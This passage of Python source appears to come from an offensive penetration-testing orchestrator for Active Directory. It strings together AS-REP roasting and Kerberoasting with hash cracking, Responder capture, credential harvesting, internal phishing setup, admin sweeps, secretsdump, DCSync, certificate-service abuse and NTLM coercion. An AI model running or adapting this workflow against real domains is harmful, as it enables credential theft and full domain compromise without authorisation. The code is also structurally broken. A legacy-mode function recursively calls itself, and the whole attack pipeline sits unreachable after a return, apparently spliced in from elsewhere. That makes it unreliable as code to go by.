        "enhanced_adcs_attack": lambda: enhanced_adcs_attack(state, args.domain, args.dc_ip, get_current_creds(state)),
        "enhanced_bloodhound_collection": lambda: enhanced_bloodhound_collection(state, args.domain, args.dc_ip, get_current_creds(state)),
        "ntlm_coercion_attacks": lambda: ntlm_coercion_attacks(state, args.domain, args.dc_ip, args.targets, get_current_creds(state))
    }
    
    print(f"\\n📁 Output directory: {args.out_dir.resolve()}")
    print(f"🎯 Target domain: {args.domain}")
    print(f"🖥️  Domain Controller: {args.dc_ip}")
    print(f"🌐 Target range: {args.targets}")
    
    # Initialize with user enumeration
    print("\\n🔍 Performing initial user enumeration...")
    enumerate_ad_users(state, args.domain, args.dc_ip, None, None)
    
    executed_techniques = []
    
    while True:
        # Update menu state based on orchestrator state
        menu.update_state(
            has_credentials=len(state.cracked_creds) > 0,
            credential_count=len(state.cracked_creds),
            admin_hosts=state.admin_hosts,
            discovered_hosts=getattr(menu.state, 'discovered_hosts', []),
            previous_techniques=[t for t, _ in executed_techniques]
        )
        
        # Display menu and get technique selection
        selected_technique = menu.display_main_menu()
        
        if selected_technique is None:
            print("\\n👋 Exiting interactive mode...")
            break
        
        print(f"\\n🚀 Executing: {selected_technique.name}")
        print(f"📝 Description: {selected_technique.description}")
        print(f"⏱️  Estimated duration: {selected_technique.estimated_duration}")
        
        # Confirm execution
        confirm = input("\\nProceed with execution? [Y/n]: ").strip().lower()
        if confirm in ['n', 'no']:
            continue
        
        # Execute the selected technique
        success = False
        try:
            if selected_technique.function_name in technique_functions:
                print(f"\\n▶️  Starting {selected_technique.name}...")
                result = technique_functions[selected_technique.function_name]()
                success = result if result is not None else True
                
                # Update state based on technique results
                if selected_technique.function_name == "enhanced_network_discovery":
                    if isinstance(result, list):
                        menu.state.discovered_hosts.extend(result)
                        menu.update_state(discovered_hosts=menu.state.discovered_hosts)
                
                elif "credential" in selected_technique.function_name:
                    # Check for new credentials
                    new_creds = len(state.cracked_creds)
                    if new_creds > menu.state.credential_count:
                        menu.update_state(credential_count=new_creds, has_credentials=True)
                
                elif selected_technique.function_name == "netexec_admin_sweep":
                    menu.update_state(admin_hosts=state.admin_hosts)
                
                print(f"✅ {selected_technique.name} completed successfully" if success else f"⚠️  {selected_technique.name} completed with issues")
                
            else:
                print(f"❌ Function {selected_technique.function_name} not implemented")
                
        except Exception as e:
            print(f"❌ Error executing {selected_technique.name}: {str(e)}")
            state.log(step="technique_error", technique=selected_technique.name, error=str(e))
        
        # Record execution
        executed_techniques.append((selected_technique.name, success))
        state.log(step="technique_executed", technique=selected_technique.name, success=success)
        
        # Show current results summary
        print(f"\\n📊 CURRENT RESULTS:")
        print(f"   • Credentials found: {len(state.cracked_creds)}")
        print(f"   • Admin hosts: {len(state.admin_hosts)}")
        print(f"   • Techniques executed: {len(executed_techniques)}")
        
        input("\\nPress Enter to continue...")
    
    # Final summary
    state.save()
    state.log(event="interactive_runner_complete", techniques_executed=len(executed_techniques))
    
    print(f"\\n🎉 Interactive session completed!")
    print(f"📁 Results saved to: {args.out_dir.resolve()}")
    print(f"📈 Techniques executed: {len(executed_techniques)}")
    print(f"🔑 Credentials discovered: {len(state.cracked_creds)}")
    print(f"💻 Admin hosts found: {len(state.admin_hosts)}")

def get_current_creds(state: State) -> List[Tuple[str, str]]:
    """Get current valid credentials from state"""
    return [(cred["user"], cred["password"]) for cred in state.cracked_creds]

def run_legacy_mode(args):
    """Run the orchestrator in legacy automated mode"""
    print("⚙️  AHUALLI LEGACY AUTOMATED MODE")
    print("=" * 40)
    ap = argparse.ArgumentParser(
        description="Interactive Ahualli Internal Penetration Testing Orchestrator",
        epilog="""
Modes:
  Interactive Mode (default): python3 ahualli_internal_orchestrator.py --interactive
  Legacy Mode: Use original command-line flags for automation
  
Examples:
  # Interactive mode with contextual technique selection
  python3 ahualli_internal_orchestrator.py --interactive \
    --dc-ip 192.168.1.10 --domain ACME.LOCAL --targets 192.168.1.0/24 \
    --out-dir runs/interactive
  
  # Legacy automated mode
  python3 ahualli_internal_orchestrator.py \
    --graph-json offensive_workflow_ids.json \
    --dc-ip 192.168.1.10 --domain ACME.LOCAL --targets 192.168.1.0/24 \
    --username user --password pass --out-dir runs/auto
        """,
        formatter_class=argparse.RawDescriptionHelpFormatter
    )
    
    # Mode selection
    ap.add_argument("--interactive", action="store_true", 
                   help="Use interactive menu for technique selection (recommended)")
    
    # Core parameters (required for both modes)
    ap.add_argument("--out-dir", required=True, type=Path, help="Workspace directory")
    ap.add_argument("--dc-ip", required=True, help="Domain Controller IP")
    ap.add_argument("--domain", required=True, help="AD Domain (e.g., ACME.LOCAL)")
    ap.add_argument("--targets", required=True, help="Target scope (e.g., 192.168.56.0/24)")
    
    # Legacy mode parameters
    ap.add_argument("--graph-json", type=Path, help="offensive_workflow_ids.json (legacy mode)")
    ap.add_argument("--username", help="DOMAIN\\user or user (legacy mode)")
    ap.add_argument("--password", help="User password (legacy mode)")
    ap.add_argument("--no-creds", action="store_true", help="Start without credentials (legacy mode)")
    
    # Legacy technique options (kept for compatibility)
    ap.add_argument("--enable-adcs", action="store_true", help="Enable ADCS certificate attacks (legacy)")
    ap.add_argument("--enable-azure", action="store_true", help="Enable Azure/Entra ID enumeration (legacy)")
    ap.add_argument("--enable-coercion", action="store_true", help="Enable NTLM coercion attacks (legacy)")
    ap.add_argument("--enable-trusts", action="store_true", help="Enable trust relationship abuse (legacy)")
    ap.add_argument("--enable-sccm", action="store_true", help="Enable SCCM exploitation (legacy)")
    ap.add_argument("--enable-enhanced-bh", action="store_true", help="Enable enhanced BloodHound collection (legacy)")
    
    # Legacy credential acquisition options
    ap.add_argument("--enable-net-discovery", action="store_true", help="Enable enhanced network discovery (legacy)")
    ap.add_argument("--enable-ldap-creds", action="store_true", help="Enable LDAP credential discovery (legacy)")
    ap.add_argument("--enable-responder-advanced", action="store_true", help="Enable advanced Responder attacks (legacy)")
    ap.add_argument("--enable-config-harvest", action="store_true", help="Enable configuration credential harvesting (legacy)")
    ap.add_argument("--enable-phishing-setup", action="store_true", help="Setup internal phishing infrastructure (legacy)")
    ap.add_argument("--responder-duration", type=int, default=180, help="Responder capture duration in seconds (legacy)")
    
    args = ap.parse_args()
    
    # Validate arguments based on mode
    if args.interactive:
        print("🎯 Starting Interactive Mode")
        return run_interactive_mode(args)
    else:
        print("⚙️  Starting Legacy Mode")
        if not args.graph_json:
            print("❌ Error: --graph-json required for legacy mode")
            print("💡 Tip: Use --interactive for guided technique selection")
            sys.exit(1)
        return run_legacy_mode(args)

    args.out_dir.mkdir(parents=True, exist_ok=True)
    state = State(args.out_dir)
    state.log(event="runner_start", params=vars(args))

    # Confirm we have the internal node (for traceability and future branching)
    internal_node = load_internal_phase(args.graph_json)
    state.log(internal_node=internal_node.get("label"))

    # === PHASE 1: CREDENTIAL ACQUISITION (HIGHEST PRIORITY) ===
    discovered_hosts = []
    discovered_creds = []
    
    # 1a) Enhanced network discovery (IPv6, mDNS, LLMNR)
    if args.enable_net_discovery:
        discovered_hosts = enhanced_network_discovery(state, args.targets, args.domain)
        state.log(step="network_discovery_done", hosts_found=len(discovered_hosts))
    
    # 1b) LDAP credential discovery (anonymous enumeration)
    if args.enable_ldap_creds:
        ldap_creds = ldap_credential_discovery(state, args.domain, args.dc_ip)
        discovered_creds.extend(ldap_creds)
        state.log(step="ldap_credential_discovery_done", creds_found=len(ldap_creds))
    
    # 1c) Advanced Responder attacks for credential capture
    if args.enable_responder_advanced:
        responder_success = advanced_responder_attacks(state, duration=args.responder_duration)
        state.log(step="advanced_responder_done", success=responder_success)
    
    # 1d) Configuration credential harvesting
    if args.enable_config_harvest and discovered_hosts:
        config_creds = configuration_credential_harvesting(state, discovered_hosts)
        discovered_creds.extend(config_creds)
        state.log(step="config_harvesting_done", creds_found=len(config_creds))
    
    # 1e) Setup internal phishing infrastructure  
    if args.enable_phishing_setup:
        phishing_setup = internal_phishing_setup(state, args.domain)
        state.log(step="internal_phishing_setup_done", success=phishing_setup)

    # 1f) Standard user enumeration
    enumerate_ad_users(state, args.domain, args.dc_ip, None if args.no_creds else args.username, None if args.no_creds else args.password)

    # 2) AS-REP roast + crack
    if asrep_roast(state, args.domain, args.dc_ip, state.paths["users"]):
        cracked_count = crack_hashes(state, state.paths["asrep_hashes"], mode=18200)  # AS-REP etype 23
        state.log(step="asrep_cracked", count=cracked_count)

    # 3) Kerberoast (needs creds) + crack
    if not args.no_creds and kerberoast(state, args.domain, args.dc_ip, args.username, args.password):
        cracked_count = crack_hashes(state, state.paths["tgs_hashes"], mode=13100)  # TGS-REP etype 23
        state.log(step="kerberoast_cracked", count=cracked_count)

    # === PHASE 2: BUILD CREDENTIAL LIST ===
    # Build candidate creds list (initial + cracked + discovered)
    creds = candidate_credentials(None if args.no_creds else args.username, None if args.no_creds else args.password, state, args.domain)
    
    # Add discovered credentials from Phase 1
    for discovered_cred in discovered_creds:
        if 'password' in discovered_cred:
            # Extract username if available, otherwise use common usernames
            username = discovered_cred.get('username', 'administrator')
            password = discovered_cred['password']
            creds.append((username, password))
    
    # Remove duplicates
    unique_creds = []
    seen = set()
    for u, p in creds:
        key = (u.lower(), p)
        if key not in seen:
            unique_creds.append((u, p))
            seen.add(key)
    creds = unique_creds
    
    state.log(step="credential_consolidation", total_creds=len(creds), 
             discovered_new=len(discovered_creds))

    # === PHASE 3: LATERAL MOVEMENT & PRIVILEGE ESCALATION ===
    
    # 3a) Lateral movement sweep with NetExec to find admin hosts
    if creds:
        admin_count = netexec_admin_sweep(state, args.targets, args.domain, creds)
        state.log(step="admin_hosts_found", count=admin_count)
    else:
        state.log(step="netexec_skipped", reason="no_creds")
    
    # 3b) Secretsdump on admin hosts (first valid credential)
    if state.admin_hosts and creds:
        dumped = secretsdump_on_admin_hosts(state, args.domain, creds)
        state.log(step="secretsdump_hosts", dumped=dumped)

    # 3c) Certipy AD CS (attempt basic ESC1/ESC8 if vulnerable)
    if creds:
        tried = certipy_find_and_attempt(state, args.domain, args.dc_ip, creds)
        state.log(step="certipy_attempted", tried=tried)

    # 3d) DCSync (if permitted)
    if creds:
        success = dcsync_if_possible(state, args.domain, args.dc_ip, creds)
        state.log(step="dcsync_done", success=success)

    # === PHASE 4: ADVANCED TECHNIQUES (CONFERENCE-VALIDATED) ===
    
    # 4a) Enhanced ADCS attacks
    if args.enable_adcs and creds:
        adcs_success = enhanced_adcs_attack(state, args.domain, args.dc_ip, creds)
        state.log(step="enhanced_adcs_done", success=adcs_success)

    # 4b) Enhanced BloodHound collection  
    if args.enable_enhanced_bh and creds:
        bh_success = enhanced_bloodhound_collection(state, args.domain, args.dc_ip, creds)
        state.log(step="enhanced_bloodhound_done", success=bh_success)

    # 4c) NTLM coercion attacks
    if args.enable_coercion and creds:
        coercion_success = ntlm_coercion_attacks(state, args.domain, args.dc_ip, args.targets, creds)
        state.log(step="ntlm_coercion_done", success=coercion_success)

    state.save()
    state.log(event="runner_complete")
    print(f"✅ Completed. Artifacts at: {args.out_dir.resolve()}")

if __name__ == "__main__":
    main()
